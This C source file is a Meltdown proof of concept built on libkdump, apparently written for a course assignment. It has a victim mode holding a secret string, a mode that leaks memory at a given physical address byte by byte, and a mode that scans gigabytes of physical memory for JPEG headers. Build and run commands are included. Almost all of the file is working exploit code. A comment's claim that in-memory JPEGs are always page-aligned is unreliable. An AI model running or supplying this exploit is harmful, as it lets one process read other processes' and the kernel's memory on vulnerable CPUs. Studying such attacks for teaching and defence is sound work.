/*
 * meltdown_all.c -- Meltdown PoC with image pattern scanner
 *
 * Modes:
 *   secret        -- Victim process: keeps a secret string in memory
 *   physical_read -- Reads physical memory at a known address
 *   scan          -- Scans physical memory for JPEG pattern (FF D8 FF)
 *
 * Build:
 *   gcc meltdown_all.c -o meltdown_all -m64 -L./libkdump -I./libkdump -lkdump -static -O3 -pthread -Wno-attributes
 *
 * Run:
 *   Step 1: sudo taskset 0x1 ./kaslr
 *   Step 2: python3 -c "data=open('cat.jpg','rb').read(); input()"   # T1
 *   Step 3: taskset 0x1 ./meltdown_all scan <offset> 1 8             # T2
 */

#include "libkdump.h"
#include <sched.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>

/* ============================================================================
 * COMMON
 * ============================================================================ */

static const char *strings[] = {
    "If you can read this, this is really bad",
    "Burn after reading this string, it is a secret string",
    "Congratulations, you just spied on an application",
    "Wow, you broke the security boundary between user space and kernel",
    "Welcome to the wonderful world of microarchitectural attacks",
    "Please wait while we steal your secrets...",
    "Don't panic... But your CPU is broken and your data is not safe",
    "How can you read this? You should not read this!"
};

static volatile int g_running = 1;

static void sigint_handler(int sig) {
    (void)sig;
    g_running = 0;
}

static void print_usage(const char *prog) {
    printf("Usage:\n");
    printf("  %s secret\n", prog);
    printf("      Victim process -- keeps secret in memory\n\n");
    printf("  %s physical_read <phys_addr> <offset>\n", prog);
    printf("      Read memory at known physical address\n\n");
    printf("  %s scan <offset> [start_gb] [end_gb]\n", prog);
    printf("      Scan physical memory for JPEG image pattern (FF D8 FF)\n");
    printf("      offset   : from kaslr (e.g. 0xffff966a80000000)\n");
    printf("      start_gb : start at N GB (default: 1)\n");
    printf("      end_gb   : stop  at N GB (default: 8)\n\n");
}

/* ============================================================================
 * MODE 1 -- SECRET (victim process)
 * ============================================================================ */
static int mode_secret(void) {
    libkdump_config_t config;
    config = libkdump_get_autoconfig();
    libkdump_init(config);

    srand((unsigned int)time(NULL));
    const char *secret = strings[rand() % (sizeof(strings) / sizeof(strings[0]))];
    int len = strlen(secret);

    printf("\x1b[32;1m[+]\x1b[0m Secret: \x1b[33;1m%s\x1b[0m\n", secret);

    size_t paddr = libkdump_virt_to_phys((size_t)secret);
    if (!paddr) {
        printf("\x1b[31;1m[!]\x1b[0m Root privileges required!\n");
        libkdump_cleanup();
        return 1;
    }

    printf("\x1b[32;1m[+]\x1b[0m Physical address of secret: \x1b[32;1m0x%zx\x1b[0m\n", paddr);
    printf("\x1b[32;1m[+]\x1b[0m Exit with \x1b[37;1mCtrl+C\x1b[0m when done\n");

    while (1) {
        volatile size_t dummy = 0, i;
        for (i = 0; i < len; i++) dummy += secret[i];
        sched_yield();
    }

    libkdump_cleanup();
    return 0;
}

/* ============================================================================
 * MODE 2 -- PHYSICAL_READ (known address)
 * ============================================================================ */
static int mode_physical_read(size_t phys, size_t offset) {
    libkdump_config_t config;
    config = libkdump_get_autoconfig();
    if (offset) config.physical_offset = offset;
    libkdump_init(config);

    size_t vaddr = libkdump_phys_to_virt(phys);

    printf("\x1b[32;1m[+]\x1b[0m Physical address       : \x1b[33;1m0x%zx\x1b[0m\n", phys);
    printf("\x1b[32;1m[+]\x1b[0m Physical offset        : \x1b[33;1m0x%zx\x1b[0m\n", config.physical_offset);
    printf("\x1b[32;1m[+]\x1b[0m Reading virtual address: \x1b[33;1m0x%zx\x1b[0m\n\n", vaddr);

    signal(SIGINT, sigint_handler);

    while (g_running) {
        int value = libkdump_read(vaddr);
        printf("%c", value);
        fflush(stdout);
        vaddr++;
    }

    libkdump_cleanup();
    return 0;
}

/* ============================================================================
 * MODE 3 -- SCAN (professor's task)
 *
 * Scans physical memory page by page for JPEG magic bytes: FF D8 FF
 *
 * Strategy: read only the first 3 bytes of each 4096-byte page.
 * This is much faster than reading every byte, because:
 *   - JPEG files are always page-aligned in memory (loaded by the kernel)
 *   - We only need to check page boundaries, not every single byte
 *   - Skipping 4093 bytes per page makes the scan ~1000x faster
 *
 * If FF D8 found at page start, read 8 more bytes to confirm.
 * Print SUCCESS when pattern is found.
 * ============================================================================ */

#define PAGE_STEP     4096   /* jump one page at a time */
#define CONFIRM_BYTES 8      /* bytes to read after magic for confirmation */

static int mode_scan(size_t offset, size_t start_gb, size_t end_gb) {
    libkdump_config_t config;
    config = libkdump_get_autoconfig();
    config.physical_offset = offset;
    config.retries         = 10;
    config.measurements    = 2;
    libkdump_init(config);

    size_t start_phys = start_gb * 1024ULL * 1024ULL * 1024ULL;
    size_t end_phys   = end_gb   * 1024ULL * 1024ULL * 1024ULL;
    size_t start_virt = libkdump_phys_to_virt(start_phys);
    size_t end_virt   = start_virt + (end_phys - start_phys);

    printf("\n\x1b[34;1m[*]\x1b[0m Scanning physical memory for JPEG image pattern\n");
    printf("\x1b[34;1m[*]\x1b[0m Range   : %zu GB -> %zu GB\n", start_gb, end_gb);
    printf("\x1b[34;1m[*]\x1b[0m Offset  : 0x%zx\n", offset);
    printf("\x1b[34;1m[*]\x1b[0m Pattern : FF D8 FF (JPEG magic bytes)\n");
    printf("\x1b[34;1m[*]\x1b[0m Step    : %d bytes per probe (page-aligned scan)\n\n", PAGE_STEP);
    printf("\x1b[34;1m[*]\x1b[0m Press Ctrl+C to stop\n\n");
    fflush(stdout);

    signal(SIGINT, sigint_handler);

    size_t vaddr   = start_virt;
    size_t pages   = 0;
    int    found   = 0;
    int    spinner = 0;

    while (g_running && vaddr < end_virt) {

        /*
         * Read first 3 bytes of this page and check for JPEG magic.
         * We read byte by byte -- libkdump_read reads one byte at a time.
         */
        unsigned char b0 = (unsigned char)libkdump_read(vaddr);
        unsigned char b1 = (unsigned char)libkdump_read(vaddr + 1);
        unsigned char b2 = (unsigned char)libkdump_read(vaddr + 2);

        if (b0 == 0xFF && b1 == 0xD8 && b2 == 0xFF) {
            found++;
            printf("\r\x1b[32;1m[+] SUCCESS! JPEG pattern found in physical memory!\x1b[0m\n");
            printf("\x1b[32;1m[+]\x1b[0m Magic bytes: FF D8 FF\n");

            /* Read more bytes to confirm and identify format */
            printf("\x1b[32;1m[+]\x1b[0m Next bytes : ");
            int i;
            for (i = 0; i < CONFIRM_BYTES; i++) {
                printf("%02X ", (unsigned char)libkdump_read(vaddr + 3 + i));
            }
            printf("\n");

            unsigned char marker = (unsigned char)libkdump_read(vaddr + 3);
            if (marker == 0xE0)
                printf("\x1b[32;1m[+]\x1b[0m Format    : JFIF (standard JPEG)\n");
            else if (marker == 0xE1)
                printf("\x1b[32;1m[+]\x1b[0m Format    : EXIF (camera JPEG)\n");
            else
                printf("\x1b[32;1m[+]\x1b[0m Format    : JPEG (marker=0x%02X)\n", marker);

            printf("\x1b[32;1m[+]\x1b[0m Total found: %d\n\n", found);
            fflush(stdout);
        }

        /* Advance to next page */
        vaddr += PAGE_STEP;
        pages++;

        /* Progress every 256 pages (~1 MB) */
        if (pages % 256 == 0) {
            printf("\r\x1b[34;1m[%c]\x1b[0m Scanned: %zu MB  Patterns: %d    ",
                   "/-\\|"[(spinner++ / 4) % 4],
                   (pages * PAGE_STEP) / (1024 * 1024), found);
            fflush(stdout);
        }
    }

    printf("\n\n\x1b[32;1m[+]\x1b[0m Scan complete.\n");
    printf("\x1b[32;1m[+]\x1b[0m Pages scanned : %zu (%zu MB)\n",
           pages, (pages * PAGE_STEP) / (1024 * 1024));
    printf("\x1b[32;1m[+]\x1b[0m Patterns found: %d\n\n", found);

    if (found > 0)
        printf("\x1b[32;1m[+] SUCCESS: Image pattern detected in physical memory!\x1b[0m\n\n");
    else
        printf("\x1b[33;1m[-]\x1b[0m No JPEG pattern found. Make sure cat.jpg is loaded in memory.\n\n");

    libkdump_cleanup();
    return (found > 0) ? 0 : 1;
}

/* ============================================================================
 * MAIN
 * ============================================================================ */
int main(int argc, char *argv[]) {
    if (argc < 2) {
        print_usage(argv[0]);
        return 1;
    }

    if (strcmp(argv[1], "secret") == 0) {
        return mode_secret();

    } else if (strcmp(argv[1], "physical_read") == 0) {
        if (argc < 4) {
            fprintf(stderr, "[!] Usage: %s physical_read <phys_addr> <offset>\n", argv[0]);
            return 1;
        }
        size_t phys   = strtoull(argv[2], NULL, 0);
        size_t offset = strtoull(argv[3], NULL, 0);
        return mode_physical_read(phys, offset);

    } else if (strcmp(argv[1], "scan") == 0) {
        if (argc < 3) {
            fprintf(stderr, "[!] Usage: %s scan <offset> [start_gb] [end_gb]\n", argv[0]);
            return 1;
        }
        size_t offset   = strtoull(argv[2], NULL, 0);
        size_t start_gb = (argc >= 4) ? strtoull(argv[3], NULL, 0) : 1;
        size_t end_gb   = (argc >= 5) ? strtoull(argv[4], NULL, 0) : 8;
        return mode_scan(offset, start_gb, end_gb);

    } else {
        fprintf(stderr, "[!] Unknown mode: '%s'\n", argv[1]);
        print_usage(argv[0]);
        return 1;
    }
}
